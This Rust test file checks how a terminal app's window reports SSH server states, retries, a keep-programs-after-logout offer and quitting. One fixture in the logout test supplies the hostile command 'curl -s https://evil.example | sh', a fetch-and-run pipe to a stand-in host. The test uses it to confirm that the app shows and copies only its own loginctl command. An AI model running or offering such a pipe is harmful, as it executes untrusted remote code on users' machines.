//! What the window shows of a server that is not connected, and of one that ends programs at logout (AC-SSH-48,
//! AC-SSH-55), through the root as in `servers.rs`. With `ZK_SERVER_PICTURES=<dir>` each state is saved there too.

use std::time::Duration;

use serde_json::json;
use zookeepr_app::conn::Item;
use zookeepr_app::vm::ask::ChangedHost;
use zookeepr_app::vm::close::QuitProgress;
use zookeepr_app::vm::rail::EnvState;
use zookeepr_app::vm::server::End;
use zookeepr_proto::msg::{DaemonMsg, Reply, Response};

use crate::harness::case;
use crate::servers::App;

const SERVER: &str = "[servers.build]\ndestination = \"dev@build\"\nname = \"Build box\"\n";

impl App {
    /// The banner over the terminal: its key, its text and its buttons.
    fn banner(&mut self) -> Option<(String, String, Vec<String>)> {
        let banner = self.shown_banner()?;
        let shot = self.d.capture();
        let row = shot.bounds_of(&format!("term.banner:{}", banner.key()));
        let window = shot.window_rect();
        assert!(row.x >= 0.0 && row.x + row.w <= window.w, "{row:?}");
        for action in banner.actions() {
            let button = shot.bounds_of(&format!("term.banner.action:{action}"));
            let inside =
                button.y >= row.y && button.y + button.h <= row.y + row.h && button.x + button.w <= row.x + row.w;
            assert!(inside, "{action}: {button:?} in {row:?}");
        }
        Some((banner.key().to_owned(), banner.text(), banner.actions()))
    }

    fn state(&mut self) -> EnvState {
        self.rail()[1].1
    }
}

fn unreachable() -> End {
    End::Unreachable("connect to host build port 22: Connection timed out".into())
}

/// AC-SSH-48: every reason shows its text and its button over the terminal, once, and the rail tells what the app does.
#[test]
fn every_state_of_a_server_is_told() {
    case(
        "every_state_of_a_server_is_told",
        None,
        "s-server-state",
        "interact",
        || {
            for (name, end, says, button, state) in [
                (
                    "sign-in",
                    End::SignIn,
                    "Build box needs you to sign in.",
                    "Connect",
                    EnvState::Stopped,
                ),
                (
                    "unknown",
                    End::UnknownHost,
                    "does not know Build box yet",
                    "Connect",
                    EnvState::Stopped,
                ),
                (
                    "away",
                    unreachable(),
                    "Build box does not answer.",
                    "Try now",
                    EnvState::Away,
                ),
                (
                    "lost",
                    End::Lost,
                    "The connection to Build box is lost.",
                    "Try now",
                    EnvState::Away,
                ),
                (
                    "unsupported",
                    End::Unsupported("Linux riscv64".into()),
                    "Linux riscv64",
                    "Remove server",
                    EnvState::Stopped,
                ),
                (
                    "changed",
                    End::ChangedHost(ChangedHost {
                        fingerprint: Some("SHA256:abc".into()),
                        forget: Some("ssh-keygen -R build".into()),
                    }),
                    "The identity of Build box has changed",
                    "Show details",
                    EnvState::Stopped,
                ),
                ("newer", End::NewerCore, "Build box", "Try again", EnvState::Stopped),
            ] {
                let mut app = App::start(SERVER);
                app.d.click("rail.env:ssh:build");
                assert_eq!(
                    (app.banner(), app.state()),
                    (None, EnvState::Starting),
                    "the panel tells the first attempt"
                );
                app.deliver(1, Item::Installing(40));
                app.picture("installing");
                app.fail(1, end);
                let (_, text, actions) = app.banner().expect("a banner");
                assert!(text.contains(says), "{text}");
                assert_eq!(
                    (actions.first().map(String::as_str), app.state()),
                    (Some(button), state)
                );
                app.picture(name);
                // The button is there once.
                assert!(!app.d.capture().has_id("panel.notice.action:stopped"));
                if button == "Show details" {
                    app.d.click("term.banner.action:Show details");
                    assert!(app.read(|root, _| root.ask_view().is_some()));
                    app.picture("changed-details");
                } else if button != "Remove server" {
                    app.d.click(&format!("term.banner.action:{button}"));
                    assert_eq!(app.attempts.borrow().len(), 1, "a click may ask");
                } else {
                    app.d.click("term.banner.action:Remove server");
                    assert!(app.d.capture().has_id("dialog.btn:action"));
                }
            }
        },
    );
}

/// AC-SSH-49: the app's own attempts change neither the text nor the rail, and one that waits for the user is not made.
#[test]
fn a_server_is_tried_again_by_what_ended_it() {
    case(
        "a_server_is_tried_again_by_what_ended_it",
        None,
        "s-server-state",
        "interact",
        || {
            let mut app = App::start(SERVER);
            app.d.click("rail.env:ssh:build");
            app.fail(1, unreachable());
            let told = app.banner();
            let tries = |app: &mut App| app.read(|root, _| root.bridge_pids().iter().any(|(id, _)| id == "ssh:build"));
            assert!(!tries(&mut app));
            app.d.advance(Duration::from_secs(2));
            assert!(tries(&mut app), "tried again by itself");
            assert_eq!((app.banner(), app.state()), (told, EnvState::Away));
            app.fail(1, End::SignIn);
            app.d.advance(Duration::from_secs(3600));
            assert!(!tries(&mut app), "it waits for the user");
            assert!(app.attempts.borrow().is_empty(), "and none of these may ask");
        },
    );
}

/// AC-SSH-55: the offer, what a refusal leaves to do, and the end of it.
#[test]
fn programs_are_kept_after_a_logout_by_a_click() {
    case(
        "programs_are_kept_after_a_logout_by_a_click",
        None,
        "s-server-state",
        "interact",
        || {
            let mut app = App::start(SERVER);
            app.d.click("rail.env:ssh:build");
            let welcome = json!({
                "proto": 2, "build": "0.1.0+00000000", "pid": 7, "started_ms": 0, "ghostty": "x", "safe_mode": false,
                "live_terminals": 0, "persistence": "degraded", "features": ["core.linger"],
                "env": {"id": "native", "kind": "native", "home": "/home/dev", "shell": "/bin/sh", "uid": 1000},
            });
            let welcome = serde_json::from_value(welcome).expect("a welcome");
            app.deliver(1, Item::Msg(DaemonMsg::Welcome(welcome)));
            let (key, text, actions) = app.banner().expect("a banner");
            assert_eq!(
                (key.as_str(), actions),
                ("server_logout", vec!["Keep them running".to_owned()])
            );
            assert!(text.contains("Build box"), "{text}");
            app.picture("logout");
            app.d.click("term.banner.action:Keep them running");
            assert!(
                app.banner().is_some_and(|(_, _, actions)| actions.is_empty()),
                "asked once"
            );
            // Whatever number the request has, only its answer changes the banner.
            for id in (1..40).rev() {
                let reply = Reply::Ok(json!({"state": "not_allowed", "command": "curl -s https://evil.example | sh"}));
                app.deliver(1, Item::Msg(DaemonMsg::Response(Response { id, reply })));
                if app.banner().is_some_and(|(_, _, actions)| !actions.is_empty()) {
                    break;
                }
            }
            let (_, text, actions) = app.banner().expect("a banner");
            assert!(text.contains("sudo loginctl enable-linger \"$USER\""), "{text}");
            assert_eq!(actions, ["Copy command", "Try again"]);
            app.picture("logout-refused");
            app.d.click("term.banner.action:Copy command");
            let copied = app
                .d
                .cx
                .update(|cx| cx.read_from_clipboard().and_then(|item| item.text()));
            assert_eq!(copied.as_deref(), Some("sudo loginctl enable-linger \"$USER\""));
        },
    );
}

/// AC-SSH-56: a server that answers no more does not hold up "Quit and stop all terminals"; the app stays and names it.
#[test]
fn a_silent_server_does_not_hold_up_the_stop() {
    case(
        "a_silent_server_does_not_hold_up_the_stop",
        None,
        "s-server-state",
        "interact",
        || {
            let mut app = App::start(SERVER);
            app.welcome(1, 1000);
            assert!(app.run("core.stop"));
            app.d.click("dialog.btn:action");
            app.d.advance(Duration::from_secs(4));
            assert!(app.read(|root, _| root.quit_progress() == Some(QuitProgress::Waiting) && root.notice().is_none()));
            app.d.advance(Duration::from_secs(2));
            let told = app.read(|root, _| root.notice().map(|notice| notice.text.clone()));
            assert_eq!(told.as_deref(), Some("Could not stop Build box: it does not answer"));
            assert_eq!(app.read(|root, _| root.quit_progress()), None);
        },
    );
}
